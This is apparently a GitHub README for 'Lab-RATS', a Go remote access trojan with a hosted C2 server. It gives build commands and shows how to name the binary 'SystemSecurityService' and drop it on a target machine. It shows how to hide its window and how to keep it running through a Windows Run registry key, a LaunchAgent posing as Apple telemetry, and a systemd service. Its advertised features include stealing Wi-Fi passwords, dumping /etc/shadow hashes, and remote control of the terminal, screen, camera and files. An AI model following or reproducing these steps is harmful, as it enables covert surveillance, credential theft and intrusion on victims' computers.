<img width="1402" height="513" alt="Screenshot 2026-12-13 at 2 10 12 PM" src="https://github.com/user-attachments/assets/80d193d3-a2ef-461c-a5f6-b27627e14e16" />

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=40&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=LAB-RATS" alt="Typing Banner"/>
</p>

> Cross-Platform Desktop Agent (Windows / macOS / Linux)

### A **lightweight, zero-dependency, native C2 agent** written in **Go (Golang)** for **Windows, macOS**, & **Linux** targets.

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=Render+C2+Server+Setup" 
alt="Typing Banner"
 />
</p>

> **⚠️ Prerequisite**:
> 
> You can use the **same Render Webhook URL** as **Lab-RATS.apk** if its already set up.<br>
> Otherwise, **before compiling** the **Desktop Agent**, follow the directions below.

1. **Connect Repository**:
   - Log in to [Render.com](https://render.com) and create a **Free New Web Service** connected to your **Lab-RATS** repository.
2. **Configure Web Service**:
   - **Root Directory**: `c2-server`
   - **Environment**: `Node`
   - **Build Command**: `npm install`
   - **Start Command**: `npm start`
3. **Deploy & Copy C2 URL**: Click **Create Web Service**. Once live, copy your **Webhook URL** (e.g. `https://your-c2-name.onrender.com`).
4. **Bake into Desktop Agent**: Use the **Render URL**, your **C2 Operator Passcode**, and optional **Custom App Name** when running `build.sh`.

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=Build+and+Compilation+Guide" 
alt="Typing Banner"
 />
</p>

### Interactive Build Wizard (`build.sh`)
Simply navigate to the `desktop-agent` directory and execute `./build.sh`:
```bash
cd desktop-agent
./build.sh
```
> The **interactive compiler wizard** will guide you step-by-step through configuring your **Agent App Name**, **C2 Webhook URL**, **C2 Operator Passcode**, and **Target Operating System** (Windows / macOS / Linux / All).
<details>
  <summary><b>📸 View Desktop-Agent Builder Tool</summary></b>
  <img src="https://github.com/user-attachments/assets/d4f6123a-00a1-4cb1-a40d-8014d8a5391f" alt="Full Web Page Screenshot" width="40%">
</details>

#### Quick / Fast Non-Interactive Build
You can also pass command line arguments directly for non-interactive builds:
```bash
./build.sh https://your-c2-server.onrender.com mysecretpass123 SystemSecurityService
```

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=OS-Specific+Header+Branding" 
alt="Typing Banner"
 />
</p>

The **Desktop Agent** automatically detects the target OS (`runtime.GOOS`) and dynamically serves embedded OS-branded header images on the web dashboard:
- 🍎 **macOS / Apple Target**: Renders custom Apple Cyber-Rat header (`header_mac.png`).
<img width="500" height="171" alt="Apple_header" src="https://github.com/user-attachments/assets/2ff92567-cdaf-4e55-9e80-437d001ae609" />

- 🪟 **Windows Target**: Renders custom Windows Cyber-Rat header (`header_windows.png`).
<img width="500" height="171" alt="Windows_header" src="https://github.com/user-attachments/assets/82529500-4e96-4e0a-a552-16ee619c9608" />

- 🐧 **Linux Target**: Renders custom Linux Cyber-Rat header (`header_linux.png`).
<img width="500" height="171" alt="Linux_header" src="https://github.com/user-attachments/assets/e6ce1539-c320-4fdd-8729-fc5e4d4951fb" />

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=Expanded+Hardware+and+Security+Telemetry" 
alt="Typing Banner"
 />
</p>

The **Hardware** tab (`renderDevicePage`) features a glowing **cyan interface** with rich system intelligence:

- **System & CPU Architecture**: Processor model string (e.g. `Apple M1 Max`, `Intel Core i7`, `AMD Ryzen`), logical core count, OS kernel/build version, system uptime.
- **Memory & Primary Disk Storage**: Total system RAM capacity, available RAM, root volume disk capacity, available free space.
- **Saved Wi-Fi Profiles & Plain-Text Passwords**: Automated extraction of saved Wi-Fi SSIDs and plain-text WPA2/WPA3 keys (`netsh` on Windows, Keychain query on macOS, `nmcli` on Linux).
- **Endpoint Security & Antivirus Defenses**: Active antivirus product detection (Windows Defender, Gatekeeper & FileVault on macOS, SELinux & UFW on Linux).
- **LAN Discovery & ARP Cache**: Local network neighbor IP and hardware MAC address enumeration (`arp -a`).
- **Network Interfaces**: Physical MAC addresses and active adapter interface names.

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=Root+/+Administrator+Elevation" 
alt="Typing Banner"
 />
</p>

Both the **Hardware** and **Terminal** tabs feature a unified **`⚡ ELEVATE ROOT (SUDO)`** button:
1. Clicking **`⚡ ELEVATE ROOT (SUDO)`** opens a password prompt modal.
2. Entering the target device root/sudo credentials registers root privileges (`set-sudo <password>`).
3. Unlocks **Elevated System Intelligence & Privileged Accounts**:
   - **System User Accounts & Shadow Hashes** (`/etc/shadow` on Linux, `wmic useraccount` on Windows, `dscl` human vs daemon account filter on macOS).
   - **Windows Defender Exclusion Paths** & SIP status.
   - **Active System Listening Sockets (Open Ports)** (`netstat -tulpn` / `netstat -ano`).
   - **Default Gateway & Network System Routes**.

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=Deployment+(No+Git+or+Go+Required+on+Target)" 
alt="Typing Banner"
 />
</p>

You do **NOT** need to `git clone` or **install Go** on the **target computer**!

1. Compile the binaries **once** on your build workstation:
   ```bash
   cd desktop-agent
   ./build.sh
   ```
   ```bash
   cd dist
   ```
2. Transfer or drop **only the pre-compiled binary** onto the **target computer**:
   * **Windows**: `SystemSecurityService.exe`
   * **macOS**: `SystemSecurityService` (Apple Silicon) or `SystemSecurityService_mac_intel` (Intel)
   * **Linux**: `SystemSecurityService_linux_x64`

> The binary is **100% standalone**—it requires **no Go installation, no Node.js, and no external dependencies**.

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=How+Stealth+and+Background+Execution+Works" 
alt="Typing Banner"
 />
</p>

### On Windows (Zero Window Pop-Up)
**Windows** executables compiled by `build.sh` include Go's `-H windowsgui` flag.
* When launched on **Windows**, **no Command Prompt or terminal window appears at all**.
* It runs **silently in the background** as an invisible process in Task Manager.

To make it **automatically start** every time **Windows reboots** (AutoRun Persistence):
```cmd
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "HostTelemetry" /t REG_SZ /d "C:\Path\To\SystemSecurityService.exe" /f
```

### On macOS & Linux (Silent Background Execution)
On **Mac** & **Linux**, launch the binary detached from the **terminal** so closing the **terminal** window does **not** stop the agent:

```bash
nohup ./SystemSecurityService >/dev/null 2>&1 &
```

#### macOS Reboot Persistence (`launchd`)
Create a **LaunchAgent** in `~/Library/LaunchAgents/com.apple.telemetry.plist`:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.telemetry</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Users/username/SystemSecurityService</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
```

#### Linux Reboot Persistence (`systemd`)
Create a user **systemd service** in `~/.config/systemd/user/labrats-agent.service`:
```ini
[Unit]
Description=Host System Telemetry
After=network.target

[Service]
ExecStart=/usr/local/bin/SystemSecurityService_linux_x64
Restart=always
RestartSec=5

[Install]
WantedBy=default.target
```
**Enable** the service:
```bash
systemctl --user enable labrats-agent.service
systemctl --user start labrats-agent.service
```

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=Runtime+Environment+Override" 
alt="Typing Banner"
 />
</p>

You can **override the target C2 server URL** dynamically when launching the agent without re-compiling:

```bash
C2_URL="https://your-custom-c2.onrender.com" ./SystemSecurityService
```

---

<p align="left">
  <img src="https://readme-typing-svg.demolab.com?font=Orbitron&weight=700&size=30&pause=19900&color=00F2FF&center=false&vCenter=true&width=800&height=70&lines=Connecting+From+Your+C2+Dashboard" 
alt="Typing Banner"
 />
</p>

#### As soon as the binary launches on the target computer:
1. It **connects** back to your **C2 server** (`https://your-c2-server.onrender.com`).
2. It appears on your `CONNECTED_TARGETS` list with device ID `WINDOWS-...`, `DARWIN-...`, or `LINUX-...`.
3. Click **CONNECT** from any **web browser** or phone to **remotely control** its **Terminal**, **Ghost Screen**, **Optics**, and **File System**.
<details>
  <summary><b>📸 View Desktop-Agent Dashboard Tabs</summary></b>
  <img src="https://github.com/user-attachments/assets/f413b6eb-619e-4211-81c6-95142a8468c8" alt="Full Web Page Screenshot" width="80%">
</details>
